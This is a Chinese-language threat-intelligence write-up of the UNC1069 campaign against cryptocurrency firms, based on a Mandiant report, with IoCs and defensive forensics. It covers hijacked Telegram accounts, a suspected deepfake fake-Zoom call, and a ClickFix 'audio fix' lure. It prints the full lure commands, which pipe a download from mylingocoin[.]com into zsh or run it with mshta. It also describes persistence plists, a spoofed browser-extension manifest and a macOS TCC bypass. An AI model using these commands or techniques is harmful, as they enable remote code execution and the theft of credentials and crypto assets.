# [事件] UNC1069 借劫持高管账号与假 Zoom 音频故障诱导加密圈执行命令

* **攻击类型**：ClickFix命令诱导（国家级逐利 APT 社交工程 × 疑似 AI 伪造高管视频会议 × 假 Zoom 音频排障终端执行）
* **活跃时间与地区**：2025.10 – 2026.02（Mandiant 于 2026-02-10 披露，样本规则与溯源跨度自 2025 年 10–11 月；UNC1069 自 2018 年起活跃，2023 年后转向 Web3） · 全球（重点打击美国、欧洲、中东及亚洲多地加密货币金融科技公司、中心化交易所 CEX、质押与钱包基础设施商、软件开发商及风投机构）
* **涉事软件与样本**：
  * **威胁行为体**：`UNC1069`（高置信度朝鲜关联经济动机组织，部分手法与 Bluenoroff 重叠）
  * **伪装与投递域名**：假 Zoom 会议网站 `zoom[.]uswe05[.]us`（经 Calendly 预约链路跳转）；载荷投递域名 `mylingocoin[.]com`（`/audio/fix/6454694440`）
  * **七大定制恶意软件家族及核心 IoC**：
    * `WAVESHAPER`（C++ 加壳后门，`/Library/Caches/com.apple.mond`，SHA-256: `b525837273dde06b86b5f93f9aeC2C29665324105b0b66f6df81884754f8080d`，YARA 关联 MD5: `c91725905b273e81e9cc6983a11c8d60`、`eb7635f4836c9e0aa4c315b18b051cb5`）
    * `HYPERCALL`（Go 下载器，`/Library/SystemSettings/com.apple.system.settings`，SHA-256: `c8f7608d4e19f6cb03680941bbd09fe969668bcb09c7ca985048a22e014dffcd`；配置 `/Library/SystemSettings/.CacheLogs.db`，SHA-256: `03f00a143b8929585c122d490b6a3895d639c17d92C2223917e3a9ca1b8d30f9`；C2: `wss://supportzm[.]com`、`wss://zmsupport[.]com`）
    * `HIDDENCALL`（Go 远控后门，由 `HYPERCALL` 内存反射注入并触发 Rosetta AOT 缓存留痕）
    * `DEEPBREATH`（Swift 窃密器，`/Library/Caches/System Settings`，SHA-256: `b452C2da7c012eda25a1403b3313444b5eb7C2c3e25eee489f1bd256f8434735`）
    * `SUGARLOADER`（C++ 历史下载器，`/Library/OSRecovery/SystemUpdater`，SHA-256: `1a30d6cdb0b98feed62563be8050db55ae0156ed437701d36a7b46aabf086ede`，MD5: `3712793d3847dd0962361aa528fa124c`；配置 `/Library/OSRecovery/com.apple.os.config`；C2: `breakdream[.]com:443`、`dreamdie[.]com:443`）
    * `CHROMEPUSH`（C++ 浏览器窃密器，`/Users/<user>/Library/Application Support/Google/Chrome/NativeMessagingHosts/Google Chrome Docs`、`Brave Browser Docs`、`/Library/Caches/chromeext`，SHA-256: `603848f37ab932dccef98ee27e3c5af9221d3b6ccfe457ccf93cb572495ac325`，伪装扩展 `chrome-extension://hennhnddfkgohngcngmflkmejacokfik/`，C2: `hxxp://cmailer[.]pro:80/upload`）
    * `SILENCELIFT`（C/C++ 后门，`/Library/Fonts/com.apple.logd`，SHA-256: `c3e5d878a30a6c46e22d1dd2089b32086c91f13f8b9c413aa84e1dbaa03b9375`，MD5: `4e4f2dfe143ba261fd8a18d1c4b58f2e`，C2: `support-zoom[.]us`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（劫持加密高管 Telegram 账号套近乎并邀约会议）

* **行为序列与强迫交互**：
  1. UNC1069 事先攻陷并劫持了一名加密货币公司高管的 Telegram 账号（该账号真实持有者事后在另一社交媒体账号公开发文，警告联系人其 Telegram 账号已遭劫持）。
  2. 攻击者利用该高管的权威身份通过 Telegram 主动接触目标 FinTech / Web3 机构受害者，在寒暄互动建立信任关系后，向其发送一个 Calendly 链接，邀约一场 30 分钟的线上视频会议。
  3. 受害者点击会议链接后，实际被导向由攻击者搭建并控制的高仿 Zoom 假会议站点 `zoom[.]uswe05[.]us`。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * Mandiant 调查指出，攻击者借用遭劫持的加密货币公司高管 Telegram 账号与目标建立信任关系（building a rapport），随后发送 Calendly 日程链接邀请对方参加一场 30 分钟的线上会议。

![阶段 1 实景（报告原图）：Mandiant 披露的 UNC1069 全球受害地域与金融科技行业分布图](../assets/report_screenshots/p4_cf/cloud-google-com-c087fb5ad9_d5ebcfde.png)

#### 阶段 2：假视频会议欺骗（疑似 AI 换脸画面与刻意制造音频故障）

* **行为序列与强迫交互**：
  1. 受害者进入 `zoom[.]uswe05[.]us` 的虚假 Zoom 会议房间后，画面中播放出另一家加密货币公司 CEO 的视频影像——受害者事后报告该视频疑似使用 AI 深度伪造（Deepfake）技术生成，用以打消目标对会议真实性的疑虑（注：Mandiant 表示因取证条件限制未能从现存痕迹独立证实 AI 模型生成细节，但该手法与此前公开披露的多起疑似使用 Deepfake 的加密圈同类攻击高度一致；且已知 UNC1069 与关联团伙 Bluenoroff 广泛使用 Gemini 与 GPT-4o 等生成式 AI 工具辅助图像视频篡改与社工准备）。
  2. 通话期间，虚假会议页面刻意制造“本地音频设备异常/无声”的假象，令受害者误以为自身终端存在麦克风或扬声器技术故障，从而自然接受页面弹出的“音频故障排查”指引。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 报告记录，在虚假 Zoom 会议页面中，攻击者借助疑似深度伪造的另一家加密公司 CEO 视频画面营造真实通话错觉，并顺势制造“端侧音频故障”假象，诱导用户按网页指引排查修复音频问题。

#### 阶段 3：端内强迫交互（诱导在终端执行混杂诊断指令的 ClickFix 载荷）

* **行为序列与强迫交互**：
  1. 假 Zoom 会议网页针对访客操作系统分别准备了 macOS 与 Windows 两套“音频故障排查（troubleshooting）”命令序列，引导受害者复制整段命令并在本机终端粘贴运行。
  2. 为降低技术受害者的警惕性，命令序列在首尾堆砌了看起来完全正常的系统音频诊断与更新指令（如 macOS 下的 `system_profiler SPAudioData`、`softwareupdate --evaluate-products --products audio --agree-to-license`、`SPSoundCardData`、`SPSpeechData`；Windows 下的 `setx audio_volume 100`、`pnputil`、`wmic sounddev`、`msdt -id AudioPlaybackDiagnostic`），但在其中间夹带了一条静默下载并执行载荷的致命指令：
     * macOS 版：`curl -A audio -s hxxp://mylingocoin[.]com/audio/fix/6454694440 | zsh`
     * Windows 版：`mshta hxxp://mylingocoin[.]com/audio/fix/6454694440`
  3. 在 Mandiant 应急响应的真实案例中，受害者在 macOS 终端粘贴执行了上述命令，立即触发 AppleScript 载荷运行，随后向主机写入首批恶意 Mach-O 二进制程序。
* **真实诱骗原话 / 界面文案**：

> **【假 Zoom 排障界面文案与原文转述】**
> * 网页故障排查模块标签：`"troubleshooting"`（故障排查）
>
> **【原文转述话术】**
> * 假 Zoom 会议网页向受害者呈现针对 macOS 或 Windows 系统的“音频故障排查”命令行指引，声称运行该组指令即可修复当前通话中的音频异常。

#### 阶段 4：七大定制家族联动部署、TCC 权限绕过与全量窃密收割

* **行为序列与强迫交互**：
  1. **初始立足点与反射内存注入**：AppleScript 执行后首先落地 C++ 加壳后门 `WAVESHAPER`（`/Library/Caches/com.apple.mond`），其以守护进程形式脱离父会话在后台采集主机名、用户名、系统启动时间、近期安装软件、硬件型号、CPU 与运行进程列表并回传 C2；随后拉取下载器 `HYPERCALL`（`/Library/SystemSettings/com.apple.system.settings`）。
  2. **`HYPERCALL` 三线并发展开**：Go 编写的 `HYPERCALL` 读取 RC4 加密配置文件（`/Library/SystemSettings/.CacheLogs.db`），通过 WebSocket（TCP 443）连接 `wss://supportzm[.]com` / `wss://zmsupport[.]com` 后执行三项分支动作：
     * 分支 A：接收服务端分块下发的动态库，等待 3 秒后调用 `NSCreateObjectFileImageFromMemory` 将 Go 后门 `HIDDENCALL` 反射注入内存，赋予攻击者交互式 Shell 控制权，并由 `HIDDENCALL` 进一步部署窃密器 `DEEPBREATH`；
     * 分支 B：部署历史 C++ 下载器 `SUGARLOADER`（`/Library/OSRecovery/SystemUpdater`），并通过手工写入 `/Library/LaunchDaemons/com.apple.system.updater.plist` 建立开机持久化，专职拉取第二款窃密器 `CHROMEPUSH`；
     * 分支 C：部署极简 C/C++ 后门 `SILENCELIFT`（`/Library/Fonts/com.apple.logd`），从 `/Library/Caches/.Logs.db` 读取唯一 ID 并向 `support-zoom[.]us` 汇报锁屏状态，在 root 权限下还可通过 `pkill -STOP -f` / `pkill -CONT -f` 主动阻断受害者 Telegram 通信。
  3. **`DEEPBREATH` 绕过 macOS TCC 全面盗取凭证与聊天记录**：Swift 编写的 `DEEPBREATH` 利用 AppleScript 驱使已拥有完全磁盘访问权限（FDA）的 `Finder` 应用重命名用户的 `com.apple.TCC` 文件夹并将 `TCC.db` 复制到暂存位置，编程注入对桌面、文稿、下载目录的访问权限后再恢复数据库，随后以 `-autodata` 参数后台重启自身，批量窃取用户钥匙串（`login.keychain-db`）、Chrome/Brave/Edge 全部配置文件下的 Cookies、登录凭证与本地扩展设置（覆盖浏览器加密钱包扩展）、两款不同版本的 Telegram 用户数据及 Apple Notes 数据库，打包为 ZIP 后经 `curl` 外传。
  4. **`CHROMEPUSH` 伪装浏览器扩展长期键盘记录与截屏**：C++ 编写的 `CHROMEPUSH` 将自身注册为 Chrome、Brave、Arc、Edge 等 Chromium 系浏览器的 Native Messaging Host（如写入 `com.google.docs.offline.json` 伪装 `"Google Docs Offline"` 扩展），每当浏览器启动即自动驻留，依据 `setting.db` 中的 `cap_on` / `coo_on` / `key_on` 开关持续执行定时截屏（`CAYYMMDDhhmmss.dat`）、键盘记录（`KLYYMMDDhhmmss.dat`）与 Cookie 提取（`CK_*.dat`），通过 HTTP POST 上传至 `hxxp://cmailer[.]pro:80/upload`，既用于直接盗取加密货币资产，也为下一轮高管身份冒充社工储备素材。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **阶段 3 网页下发的双平台“音频排障”ClickFix 命令全文**：
  * **macOS 载荷命令（混入 6 条正常音频诊断/更新命令作掩护）**：
```bash
system_profiler SPAudioData
softwareupdate --evaluate-products --products audio --agree-to-license
curl -A audio -s hxxp://mylingocoin[.]com/audio/fix/6454694440 | zsh
system_profiler SPSoundCardData
softwareupdate --evaluate-products --products soundcard
system_profiler SPSpeechData
softwareupdate --evaluate-products --products speech --agree-to-license
```
  * **Windows 载荷命令**：
```bat
setx audio_volume 100
pnputil /enum-devices /connected /class "Audio"
mshta hxxp://mylingocoin[.]com/audio/fix/6454694440
wmic sounddev get Caption, ProductName, DeviceID, Status
msdt -id AudioPlaybackDiagnostic
exit
```
* **持久化与浏览器扩展伪装配置文件**：
  * **`SUGARLOADER` 持久化 LaunchDaemon（`/Library/LaunchDaemons/com.apple.system.updater.plist`）**：
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Label</key>
	<string>com.apple.system.updater</string>
	<key>ProgramArguments</key>
	<array>
	<string>/Library/OSRecovery/SystemUpdater</string>
	</array>
	<key>RunAtLoad</key>
 	<true/>
	<key>KeepAlive</key>
	<false/>
	<key>ExitTimeOut</key>
	<integer>10</integer>
</dict>
</plist>
```
  * **`CHROMEPUSH` Chrome Native Messaging Host 伪装清单（`com.google.docs.offline.json`）**：
```json
{
  "name": "com.google.docs.offline",
  "description": "Native messaging for Google Docs Offline extension",
  "path": "%HOME%/Library/Application Support/Google/Chrome/NativeMessagingHosts/Google Chrome Docs",
  "type": "stdio",
  "allowed_origins": [ "chrome-extension://hennhnddfkgohngcngmflkmejacokfik/" ]
}
```
* **`HYPERCALL` WebSocket C2 协议与 Rosetta AOT 反射加载取证特征**：
  * `HYPERCALL` 使用硬编码 16 字节 RC4 密钥解密 `/Library/SystemSettings/.CacheLogs.db`，经 WebSocket 发送 JSON 注册消息 `{"type": "loader", "client_id": <client_id>}` 与下载请求 `{"type": "get_binary", "system": "darwin"}`，在收到 `{"type": "end_chunks"}` 并回复 `{"type": "down_ok"}` 后等待 3 秒，调用 `NSCreateObjectFileImageFromMemory` 反射加载 x86_64 架构动态库（会在 `/tmp/NSCreateObjectFileImageFromMemory-[A-Za-z0-9]{8}` 落盘过渡并在 Rosetta 缓存生成 AOT 翻译文件，暴露 `_t/common.*` 与 `t_loader/*` 符号及构建路径 `/Users/mac/Documents/go_t/...`）。
  * `DEEPBREATH` 利用 Finder 具备 FDA 权限的机制篡改 `TCC.db`（相关字符串含 `TccClickJack`、`com.apple.TCC" as alias`、`-autodata`）；同时因主机未部署第三方 EDR，Mandiant 通过解析 macOS XProtect Behavioral Service（XBS）的 SQLite 数据库 `/var/protected/xprotect/XPdb` 完整还原了已删除恶意程序的路径、SHA-256 与执行时序。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [UNC1069 Targets Cryptocurrency Sector with New Tooling and AI-Enabled Social Engineering - Google Cloud (Mandiant)](https://cloud.google.com/blog/topics/threat-intelligence/unc1069-targets-cryptocurrency-ai-social-engineering)
  * [2025 Mid-year Blockchain Security and AML Report - SlowMist](https://www.slowmist.com/report/SlowMist-first-half-of-the-2025-report(EN).pdf)
